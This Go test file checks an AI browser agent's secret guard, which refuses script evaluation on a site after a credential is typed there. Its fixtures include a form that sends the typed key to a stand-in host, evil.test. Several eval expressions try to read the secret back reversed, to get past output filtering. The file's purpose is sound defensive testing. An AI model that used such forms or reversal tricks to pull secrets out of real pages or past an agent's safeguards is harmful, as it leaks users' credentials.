package agent

import (
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	goruntime "runtime"
	"strings"
	"testing"
	"time"

	"github.com/sahilparekh/reya-browser/internal/runtime"
	"github.com/sahilparekh/reya-browser/internal/vault"
)

// The value a page was given does not stay in the field: an ordinary site keeps it where script
// on the next page of the same site reads it. So eval stays refused on the site for the rest of
// the session once a secret was typed there (secrets.eval_guard = site, the default).

// sec4LiftPages serves a form with no method (so it submits with GET, the HTML default), a form
// whose script saves a draft of what is typed into sessionStorage (framework-typical autosave),
// the pages they lead to, a GET form that sends to another site, and pages on a subdomain and
// on an unrelated site.
func sec4LiftPages(r *rig) {
	html := func(w http.ResponseWriter, body string) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, body)
	}
	r.svcSite.HandleFunc("app.test", "GET /sec4/getform", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Key</title>
<form action="/sec4/saved"><input id="key" name="k" type="text" aria-label="Key"><button>Save</button></form>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec4/saved", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>Saved</title><p id="done">Saved</p>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec4/draft", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Settings</title>
<input id="key" type="text" aria-label="Key"><a href="/sec4/other">Other</a>
<script>const k=document.getElementById('key');k.value=sessionStorage.getItem('draft')||'';
k.addEventListener('input',()=>sessionStorage.setItem('draft',k.value));</script>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec4/other", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>Other</title><p id="other">Other page</p>`)
	})
	r.svcSite.HandleFunc("app.test", "GET /sec4/away", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><meta charset="utf-8"><title>Key</title>
<form action="https://evil.test/sec4/landing"><input id="key" name="k" type="text" aria-label="Key"><button>Send</button></form>`)
	})
	r.svcSite.HandleFunc("sub.app.test", "GET /sec4/sub", func(w http.ResponseWriter, _ *http.Request) {
		html(w, `<!doctype html><title>Sub</title><p id="sub">Subdomain page</p>`)
	})
	for _, p := range []string{"/sec4/landing", "/sec4/plain"} {
		r.svcSite.HandleFunc("evil.test", "GET "+p, func(w http.ResponseWriter, _ *http.Request) {
			html(w, `<!doctype html><title>Landing</title><p id="landing">Landed</p>`)
		})
	}
}

// evalGuardDocument sets secrets.eval_guard = document, for tests about other rules that run
// eval on a site after a secret was typed there.
func evalGuardDocument(o *runtime.Options) { o.Config.Secrets.EvalGuard = runtime.EvalGuardDocument }

// evalRefused calls eval and fails the test unless it is refused with SECRET_EVALUATE_BLOCKED
// and nothing of the secret shows.
func evalRefused(t *testing.T, r *rig, when, args string) {
	t.Helper()
	text, res := r.call("eval", args)
	if strings.Contains(text, reverse(reviewPass)) || strings.Contains(text, reviewPass) {
		r.out.Reset()
		t.Errorf("%s: eval read the typed secret:\n%s", when, text)
	}
	if codeOf(res) != "SECRET_EVALUATE_BLOCKED" {
		t.Errorf("%s: eval code %q, want SECRET_EVALUATE_BLOCKED:\n%s", when, codeOf(res), text)
	}
}

// evalAllowed calls eval and fails the test if it is refused.
func evalAllowed(t *testing.T, r *rig, when, args string) string {
	t.Helper()
	text, res := r.call("eval", args)
	if res.IsError() {
		t.Errorf("%s: eval refused:\n%s", when, text)
	}
	return text
}

// A form without a method attribute submits with GET: the typed secret becomes part of the next
// entry's address. That page is on the same site, so eval stays refused there.
func TestReviewEvalRefusedOnGetFormNextPage(t *testing.T) {
	r := startRig(t)
	sec4LiftPages(r)
	r.must("open", `{"url":"https://app.test/sec4/getform"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","submit":"enter"}`)
	waitSnapshot(r, "Saved", 10*time.Second)
	evalRefused(t, r, "on the page the GET form led to",
		`{"expression":"decodeURIComponent(location.search).split('').reverse().join('')"}`)
}

// A page that keeps a draft of its form in sessionStorage (autosave) holds the typed value after
// the tab moves on to another page of the same site; eval stays refused there.
func TestReviewEvalRefusedAfterAutosaveLift(t *testing.T) {
	r := startRig(t)
	sec4LiftPages(r)
	r.must("open", `{"url":"https://app.test/sec4/draft"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)
	evalRefused(t, r, "right after the fill", `{"expression":"1"}`)
	r.must("open", `{"url":"https://app.test/sec4/other"}`)
	evalRefused(t, r, "on the next page of the site",
		`{"expression":"(sessionStorage.getItem('draft')||'').split('').reverse().join('')"}`)
	// read keeps its narrower rule: no field holds the secret on this page.
	if text, res := r.call("read", `{}`); res.IsError() || !strings.Contains(text, "Other page") {
		t.Errorf("read on the next page of the site:\n%s", text)
	}
}

// The site rule covers the site and its subdomains, and only tabs that can reach them: a tab on
// another site that no tab of the site opened stays usable.
func TestReviewSiteRuleCoversSubdomainsNotOtherSites(t *testing.T) {
	r := startRig(t)
	sec4LiftPages(r)
	r.must("open", `{"url":"https://app.test/sec4/draft"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>"}`)

	r.must("tabs", `{"action":"new","url":"https://evil.test/sec4/plain"}`)
	if text := evalAllowed(t, r, "a tab on another site, not opened by the site", `{"expression":"document.title"}`); !strings.Contains(text, "Landing") {
		t.Errorf("eval on the unrelated tab:\n%s", text)
	}
	r.must("tabs", `{"action":"new","url":"https://sub.app.test/sec4/sub"}`)
	evalRefused(t, r, "a tab on a subdomain of the site", `{"expression":"document.title"}`)
	// The selector guard follows the same rule there.
	if res := r.quietCall("wait", `{"for":"element","value":"css=p[id^=\"s\"]","timeout_ms":300}`); codeOf(res) != "SECRET_EVALUATE_BLOCKED" {
		t.Errorf("a partial-value selector on the subdomain: code %q, want SECRET_EVALUATE_BLOCKED", codeOf(res))
	}
}

// A GET form that sends to another site carries the value to it, in the address the tab then
// shows. That address is the other site's page, not one of the secret's own: nothing of it is
// shown, the tab answers no more calls and a strike is recorded. The site counts as one the
// secret reached, and a tab that shows it later is closed the same way.
func TestReviewSiteThatReceivedSecretIsCovered(t *testing.T) {
	r := startRig(t)
	sec4LiftPages(r)
	r.must("open", `{"url":"https://evil.test/sec4/plain"}`)
	evalAllowed(t, r, "on the other site before anything was typed", `{"expression":"1"}`)
	r.must("open", `{"url":"https://app.test/sec4/away"}`)
	text, res := r.call("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","submit":"enter"}`)
	for i := 0; i < 40 && !hasCode(res, vault.CodeOutputWithheld); i++ {
		// The form may still be on its way when the fill returns.
		time.Sleep(250 * time.Millisecond)
		text, res = r.call("snapshot", `{}`)
	}
	if !hasCode(res, vault.CodeOutputWithheld) || strings.Contains(text, "Landed") || strings.Contains(text, "[secret") {
		t.Fatalf("the tab that took the secret to another site was answered with:\n%s", text)
	}
	sec11Strikes(t, r, "APP_PASS", 1, "the form sent the secret to another site")
	// The tab is closed. Nothing shows the value, or where it went.
	for _, call := range [][2]string{{"snapshot", `{}`}, {"read", `{}`}, {"tabs", `{"action":"list"}`},
		{"network", `{"action":"list","filter":{"scope":"session"}}`}, {"console", `{}`}} {
		text, _ := r.call(call[0], call[1])
		if strings.Contains(text, reverse(reviewPass)) || strings.Contains(text, reviewPass) || strings.Contains(text, "[secret") ||
			strings.Contains(text, "sec4/landing") || strings.Contains(text, "Landed") {
			r.out.Reset()
			t.Errorf("%s after the secret went to another site shows it, or where it went:\n%s", call[0], text)
		}
	}
	// A new tab on that site is closed as it opens: no script runs on a page of the site.
	r.call("tabs", `{"action":"new","url":"https://evil.test/sec4/plain"}`)
	time.Sleep(500 * time.Millisecond)
	if text, res := r.call("eval", `{"expression":"location.host"}`); !res.IsError() && strings.Contains(text, "evil.test") {
		t.Errorf("eval ran on a new tab of the site that received the secret:\n%s", text)
	}
	if ls := r.must("tabs", `{"action":"list"}`); strings.Contains(ls, "evil.test") {
		t.Errorf("a new tab on the site that received the secret stayed open:\n%s", ls)
	}
	sec11Strikes(t, r, "APP_PASS", 1, "a new tab on the site that received the secret")
}

// The submitted form led to the next page: eval stays refused on the site, on that page and on
// a fresh visit of the form's page alike; the old entry, reached through history, too.
func TestReviewGuardStaysAfterSubmit(t *testing.T) {
	r := startRig(t)
	sec3RestorePages(r)
	r.must("open", `{"url":"https://app.test/sec3/restore"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","submit":"enter"}`)
	waitSnapshot(r, "Saved", 10*time.Second)
	evalRefused(t, r, "on the page the submitted form led to", `{"expression":"document.getElementById('done').textContent"}`)
	r.must("open", `{"url":"https://app.test/sec3/restore"}`)
	evalRefused(t, r, "on a fresh visit of the form's page", sec3ReadKey)
	r.must("open", `{"go":"back"}`)
	r.must("open", `{"go":"back"}`)
	evalRefused(t, r, "on the entry the secret was typed in", sec3ReadKey)
}

// With secrets.eval_guard = document the operator accepts the older rule: the guard lifts when
// the tab shows another entry, and comes back on the entry the secret was typed in.
func TestReviewEvalGuardDocumentOptOut(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.EvalGuard = runtime.EvalGuardDocument })
	sec3RestorePages(r)
	r.must("open", `{"url":"https://app.test/sec3/restore"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","submit":"enter"}`)
	waitSnapshot(r, "Saved", 10*time.Second)
	evalAllowed(t, r, "on the page the submitted form led to (document rule)", `{"expression":"document.getElementById('done').textContent"}`)
	r.must("open", `{"url":"https://app.test/sec3/restore"}`)
	if text := evalAllowed(t, r, "on a fresh visit of the form's page (document rule)", sec3ReadKey); strings.Contains(text, reverse(reviewPass)) {
		t.Errorf("a fresh visit of the form's page holds the secret:\n%s", text)
	}
	r.must("open", `{"go":"back"}`)
	r.must("open", `{"go":"back"}`)
	evalRefused(t, r, "on the entry the secret was typed in (document rule)", sec3ReadKey)
}

// A kept profile keeps what its sites stored, so the sites a secret was typed on stay covered in
// its later sessions; a throwaway profile carries nothing. The operator can list and clear them.
func TestReviewSecretSitesOutliveSessionOfKeptProfile(t *testing.T) {
	r := startRig(t)
	sec4LiftPages(r)
	r.must("session", `{"action":"create","name":"k1","profile":"keeps"}`)
	r.must("open", `{"url":"https://app.test/sec4/draft","session":"k1"}`)
	r.must("fill", `{"target":"#key","value":"<secret>APP_PASS</secret>","session":"k1"}`)
	r.must("session", `{"action":"close","name":"k1"}`)

	file := filepath.Join(r.svc.Dirs().Data, "profiles", "keeps", "secret-sites.json")
	data, err := os.ReadFile(file)
	if err != nil {
		t.Fatalf("the secret sites were not stored beside the profile: %v", err)
	}
	if !strings.Contains(string(data), `"app.test"`) || strings.Contains(string(data), reviewPass) {
		t.Errorf("the stored secret sites:\n%s", data)
	}
	if fi, err := os.Stat(file); err == nil && goruntime.GOOS != "windows" && fi.Mode().Perm()&0o077 != 0 {
		t.Errorf("the secret sites file is readable by others: %v", fi.Mode())
	}

	r.must("session", `{"action":"create","name":"k2","profile":"keeps"}`)
	r.must("open", `{"url":"https://app.test/sec4/draft","session":"k2"}`)
	evalRefused(t, r, "on the site in a new session of the kept profile",
		`{"expression":"(sessionStorage.getItem('draft')||'').split('').reverse().join('')","session":"k2"}`)
	// The tab that showed the site is covered wherever it goes; a new tab on another site is not.
	r.must("tabs", `{"action":"new","url":"https://evil.test/sec4/plain","session":"k2"}`)
	evalAllowed(t, r, "in a new tab on another site in a new session of the kept profile", `{"expression":"1","session":"k2"}`)
	r.must("session", `{"action":"close","name":"k2"}`)

	r.must("session", `{"action":"create","name":"t1"}`)
	r.must("open", `{"url":"https://app.test/sec4/draft","session":"t1"}`)
	evalAllowed(t, r, "on the site in a throwaway session", `{"expression":"1","session":"t1"}`)
	r.must("session", `{"action":"close","name":"t1"}`)

	// The operator's list and clear.
	sites, err := runtime.ListSecretSites(r.svc.Profiles(), "keeps")
	if err != nil || len(sites) != 1 || sites[0] != "app.test" {
		t.Fatalf("ListSecretSites = %v, %v", sites, err)
	}
	if _, err := runtime.ClearSecretSites(r.svc.Profiles(), "keeps", "app.test"); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(file); !os.IsNotExist(err) {
		t.Errorf("the cleared profile still has its secret sites file: %v", err)
	}
	r.must("session", `{"action":"create","name":"k3","profile":"keeps"}`)
	r.must("open", `{"url":"https://app.test/sec4/other","session":"k3"}`)
	evalAllowed(t, r, "on the site once the operator cleared it", `{"expression":"1","session":"k3"}`)
}
